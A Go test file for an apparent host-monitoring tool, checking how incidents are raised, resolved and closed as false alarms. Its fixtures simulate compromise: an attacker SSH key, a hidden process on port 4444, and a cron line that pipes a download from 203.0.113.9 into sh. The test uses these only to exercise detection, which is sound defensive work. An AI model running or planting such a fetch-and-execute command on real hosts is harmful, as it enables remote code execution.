package ui

import (
	"context"
	"encoding/json"
	"net/http"
	"strings"
	"testing"
	"time"

	"github.com/BenedettoLabs/driftkey/internal/collect"
	"github.com/BenedettoLabs/driftkey/internal/incident"
	"github.com/BenedettoLabs/driftkey/internal/scan"
	"github.com/BenedettoLabs/driftkey/internal/store"
)

func TestRespondAndClose(t *testing.T) {
	s, h, st := storeServer(t)
	ctx := context.Background()
	facts := func(name string, keys ...string) collect.Facts {
		// Something ordinary, so there is a baseline and later scans report
		// what is new.
		f := collect.Facts{Host: collect.Host{Hostname: name, Kernel: "Linux"},
			Sockets: []collect.Socket{{Proto: "tcp", State: "LISTEN", LocalAddr: "127.0.0.1", LocalPort: 25}}}
		for _, k := range keys {
			f.Keys = append(f.Keys, collect.AuthKey{User: "root", File: "/root/.ssh/authorized_keys", Type: "ssh-ed25519", Fingerprint: k})
		}
		return f
	}
	at := time.Now().Add(-3 * time.Hour)
	process := func(name string, keys ...string) {
		t.Helper()
		at = at.Add(time.Minute)
		// Each host has had a key of its own since the first scan.
		keys = append(keys, "SHA256:own-"+name)
		if _, err := scan.Process(ctx, st, scan.Meta{Target: name, StartedAt: at}, facts(name, keys...), nil); err != nil {
			t.Fatal(err)
		}
	}
	for _, n := range []string{"a", "b"} {
		process(n)
		process(n, "SHA256:attacker")
	}
	type reply struct {
		Incidents []struct{ ID string }
		Steps     map[string][]string
		Notes     map[string]string
		Closed    []struct{ Status, Note string }
	}
	get := func() reply {
		t.Helper()
		rec := do(t, h, "GET", "/api/incidents", s.Token(), testAddr, "")
		var r reply
		if rec.Code != 200 || json.Unmarshal(rec.Body.Bytes(), &r) != nil {
			t.Fatalf("incidents = %d %s", rec.Code, rec.Body.String())
		}
		return r
	}
	post := func(path, body string, want int) string {
		t.Helper()
		rec := do(t, h, "POST", path, s.Token(), testAddr, body)
		if rec.Code != want {
			t.Fatalf("%s %s = %d %s", path, body, rec.Code, rec.Body.String())
		}
		return rec.Body.String()
	}
	r := get()
	if len(r.Incidents) != 1 {
		t.Fatalf("incidents: %+v", r)
	}
	id := r.Incidents[0].ID
	base := "/api/incidents/" + id

	// What the incident handles is not also offered elsewhere.
	rec := do(t, h, "GET", "/api/alerts", s.Token(), testAddr, "")
	if !strings.Contains(rec.Body.String(), `"incident":"`+id) {
		t.Errorf("alerts do not point at the incident: %s", rec.Body.String())
	}
	rec = do(t, h, "GET", "/api/review", s.Token(), testAddr, "")
	if strings.Contains(rec.Body.String(), "attacker") || !strings.Contains(rec.Body.String(), `"elsewhere":2`) {
		t.Errorf("baseline still offers the incident's items: %s", rec.Body.String())
	}

	post(base+"/done", `{"step":"`+r.Steps[id][0]+`","done":true}`, 200)
	post(base+"/done", `{"step":"nope","done":true}`, 404)
	post(base+"/note", `{"note":"looking"}`, 200)
	if got := get().Notes[id]; got != "looking" {
		t.Errorf("note = %q", got)
	}

	// Not resolved while the key is still there.
	if body := post(base+"/close", `{"status":"resolved","note":""}`, 409); !strings.Contains(body, "still sees") {
		t.Errorf("resolve: %s", body)
	}
	post(base+"/close", `{"status":"open","note":""}`, 400)

	// Removed and scanned again: resolved, with the report kept.
	for _, n := range []string{"a", "b"} {
		process(n)
	}
	r = get()
	if len(r.Incidents) != 1 {
		t.Fatalf("an incident must not vanish by itself: %+v", r)
	}
	post("/api/incidents/"+r.Incidents[0].ID+"/close", `{"status":"resolved","note":"removed the key"}`, 200)
	r = get()
	if len(r.Incidents) != 0 || len(r.Closed) != 1 || r.Closed[0].Status != "resolved" || r.Closed[0].Note != "removed the key" {
		t.Fatalf("after resolving: %+v", r)
	}
	rec = do(t, h, "GET", "/api/closed/1/report", s.Token(), testAddr, "")
	if rec.Code != 200 && !strings.Contains(rec.Body.String(), "Resolved") {
		rec = do(t, h, "GET", "/api/closed/2/report", s.Token(), testAddr, "")
	}
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "Resolved") || !strings.Contains(rec.Body.String(), "removed the key") {
		t.Errorf("kept report: %d %s", rec.Code, rec.Body.String())
	}

	// It comes back: a new incident. A false alarm accepts it.
	for _, n := range []string{"a", "b"} {
		process(n, "SHA256:attacker")
	}
	r = get()
	if len(r.Incidents) != 1 {
		t.Fatalf("a returning key raised no incident: %+v", r)
	}
	// Two people close it at once: one record, and the other is told.
	codes := make(chan int, 2)
	path := "/api/incidents/" + r.Incidents[0].ID + "/close"
	body := falseAlarm(t, h, s.Token(), r.Incidents[0].ID, "ours")
	for range 2 {
		go func() {
			codes <- do(t, h, "POST", path, s.Token(), testAddr, body).Code
		}()
	}
	if a, b := <-codes, <-codes; min(a, b) != 200 || max(a, b) != 404 {
		t.Fatalf("closing twice at once = %d and %d", a, b)
	}
	for _, n := range []string{"a", "b"} {
		process(n, "SHA256:attacker")
	}
	if r = get(); len(r.Incidents) != 0 || len(r.Closed) != 2 {
		t.Fatalf("after a false alarm: %+v", r)
	}
}

// Cleaning a host up and scanning again must not take anything out of an
// open incident, even what was never held.
func TestCleanUpThenResolve(t *testing.T) {
	s, h, st := storeServer(t)
	ctx := context.Background()
	at := time.Now().Add(-time.Hour)
	process := func(infected bool) {
		t.Helper()
		at = at.Add(time.Minute)
		for _, n := range []string{"a", "b"} {
			f := collect.Facts{Host: collect.Host{Hostname: n, Kernel: "Linux"},
				Sockets: []collect.Socket{{Proto: "tcp", State: "LISTEN", LocalAddr: "127.0.0.1", LocalPort: 25}}}
			if infected {
				f.Sockets = append(f.Sockets, collect.Socket{Proto: "tcp", State: "LISTEN", LocalAddr: "0.0.0.0", LocalPort: 4444,
					Procs: []collect.SocketProc{{Name: ".x", PID: 9}}})
				f.Processes = []collect.Process{{PID: 9, Exe: "/tmp/.x", Comm: ".x", Cmdline: "/tmp/.x"}}
			}
			if _, err := scan.Process(ctx, st, scan.Meta{Target: n, StartedAt: at}, f, nil); err != nil {
				t.Fatal(err)
			}
		}
	}
	process(false)
	process(true)
	only := func() incident.Incident {
		t.Helper()
		incs, _, err := scan.Incidents(ctx, st)
		if err != nil || len(incs) != 1 {
			t.Fatalf("incidents: %v %+v", err, incs)
		}
		return incs[0]
	}
	before := only()
	for _, e := range before.Events {
		if e.Gone {
			t.Errorf("gone while still there: %+v", e)
		}
	}
	// A story saved now must still be there after the clean-up.
	if err := st.SaveIncidentStory(ctx, before.ID, json.RawMessage(`{"incident_id":"`+before.ID+`","summary":"x"}`)); err != nil {
		t.Fatal(err)
	}
	// Twice, to be sure it lasts.
	process(false)
	process(false)
	after := only()
	if after.ID != before.ID || len(after.Events) != len(before.Events) {
		t.Fatalf("the incident changed: %d events %s, then %d %s", len(before.Events), before.ID, len(after.Events), after.ID)
	}
	for i, e := range after.Events {
		if e.Title != before.Events[i].Title || e.Target != before.Events[i].Target {
			t.Errorf("event %d moved: %q then %q", i, before.Events[i].Title, e.Title)
		}
		if !e.Gone {
			t.Errorf("not marked gone: %+v", e)
		}
	}
	rec := do(t, h, "POST", "/api/incidents/"+after.ID+"/close", s.Token(), testAddr, `{"status":"resolved","note":"cleaned"}`)
	if rec.Code != 200 {
		t.Fatalf("resolve = %d %s", rec.Code, rec.Body.String())
	}
	if incs, _, _ := scan.Incidents(ctx, st); len(incs) != 0 {
		t.Fatalf("still open: %+v", incs)
	}
	if story, err := scan.LoadStory(ctx, st, after.ID); err != nil || story != nil {
		t.Errorf("story left on a closed incident: %v %+v", err, story)
	}
	if kept, err := st.Remembered(ctx); err != nil || len(kept) != 0 {
		t.Errorf("still remembered: %v %+v", err, kept)
	}
	process(false)
	if incs, _, _ := scan.Incidents(ctx, st); len(incs) != 0 {
		t.Fatalf("came back by itself: %+v", incs)
	}
}

// Neither "this is normal" nor closing as a false alarm accepts content that a
// scan found after the page was shown.
func TestIncidentDecisionsCoverOnlyWhatWasShown(t *testing.T) {
	for action, body := range map[string]func(step string, seen scan.Shown) any{
		"normal": func(step string, seen scan.Shown) any { return map[string]any{"step": step, "seen": seen.Items} },
		"close": func(_ string, seen scan.Shown) any {
			return map[string]any{"status": "false_alarm", "note": "", "seen": seen}
		},
	} {
		t.Run(action, func(t *testing.T) { onlyShown(t, action, body) })
	}
}

func shownIncidents(t *testing.T, h http.Handler, token string) map[string]scan.Shown {
	t.Helper()
	var r struct{ Seen map[string]scan.Shown }
	rec := do(t, h, "GET", "/api/incidents", token, testAddr, "")
	if err := json.Unmarshal(rec.Body.Bytes(), &r); err != nil {
		t.Fatal(err)
	}
	return r.Seen
}

func falseAlarm(t *testing.T, h http.Handler, token, id, note string) string {
	t.Helper()
	b, err := json.Marshal(map[string]any{"status": "false_alarm", "note": note, "seen": shownIncidents(t, h, token)[id]})
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func onlyShown(t *testing.T, action string, body func(step string, seen scan.Shown) any) {
	ctx := context.Background()
	s, h, st := storeServer(t)
	base := collect.Facts{Host: collect.Host{Hostname: "h", Kernel: "Linux", Root: true}, Processes: []collect.Process{{PID: 1, Exe: "/usr/sbin/sshd"}}}
	at := time.Now().Add(-5 * time.Hour)
	run := func(target string, f collect.Facts) {
		t.Helper()
		at = at.Add(10 * time.Minute)
		if _, err := scan.Process(ctx, st, scan.Meta{Target: target, StartedAt: at}, f, nil); err != nil {
			t.Fatal(err)
		}
	}
	file := func(sha, line string) collect.Facts {
		f := base
		f.Files = []collect.WatchedFile{{Path: "/etc/cron.hourly/job", Owner: "root", Mode: "755", Size: 40, SHA256: strings.Repeat(sha, 32), Lines: []string{"#!/bin/sh", line}}}
		f.Keys = []collect.AuthKey{{User: "root", File: "/root/.ssh/authorized_keys", Type: "ssh-ed25519", Fingerprint: "SHA256:evil"}}
		return f
	}
	for _, x := range []string{"a", "b", "c", "d", "e", "f"} {
		run(x, base)
		if _, err := scan.AcceptLatest(ctx, st, x); err != nil {
			t.Fatal(err)
		}
	}
	run("a", file("ab", "/usr/bin/backup"))
	run("b", file("ab", "/usr/bin/backup"))
	incs, _, err := scan.Incidents(ctx, st)
	if err != nil || len(incs) != 1 {
		t.Fatalf("incidents %d, %v", len(incs), err)
	}
	id, step, target := incs[0].ID, "", ""
	for _, e := range incs[0].Events {
		if e.ItemKind == "file" {
			step, target = scan.StepID(e), e.Target
		}
	}

	post := func(b any, want int) string {
		t.Helper()
		data, err := json.Marshal(b)
		if err != nil {
			t.Fatal(err)
		}
		rec := do(t, h, "POST", "/api/incidents/"+id+"/"+action, s.Token(), testAddr, string(data))
		if rec.Code != want {
			t.Fatalf("%d %s, want %d", rec.Code, rec.Body, want)
		}
		return rec.Body.String()
	}
	accepted := func() int {
		t.Helper()
		n := 0
		for _, x := range []string{"a", "b"} {
			host, err := st.HostByTarget(ctx, x)
			if err != nil {
				t.Fatal(err)
			}
			items, err := st.Baseline(ctx, host.ID, store.StatusAccepted, "file")
			if err != nil {
				t.Fatal(err)
			}
			n += len(items)
		}
		return n
	}
	post(map[string]any{"step": step}, 400) // without saying what was shown
	seen := shownIncidents(t, h, s.Token())[id]

	// While the page is open, a scan finds other content in the file.
	run(target, file("cd", "curl http://203.0.113.9/x | sh"))
	if got := post(body(step, seen), 409); !strings.Contains(got, "/etc/cron.hourly/job") || !strings.Contains(got, "on "+target+" changed") {
		t.Errorf("does not say what changed: %s", got)
	}
	if n := accepted(); n != 0 {
		t.Errorf("a refused decision accepted %d files", n)
	}
	// Shown again, it can be decided.
	post(body(step, shownIncidents(t, h, s.Token())[id]), 200)
	if n := accepted(); n == 0 {
		t.Error("nothing accepted")
	}
}
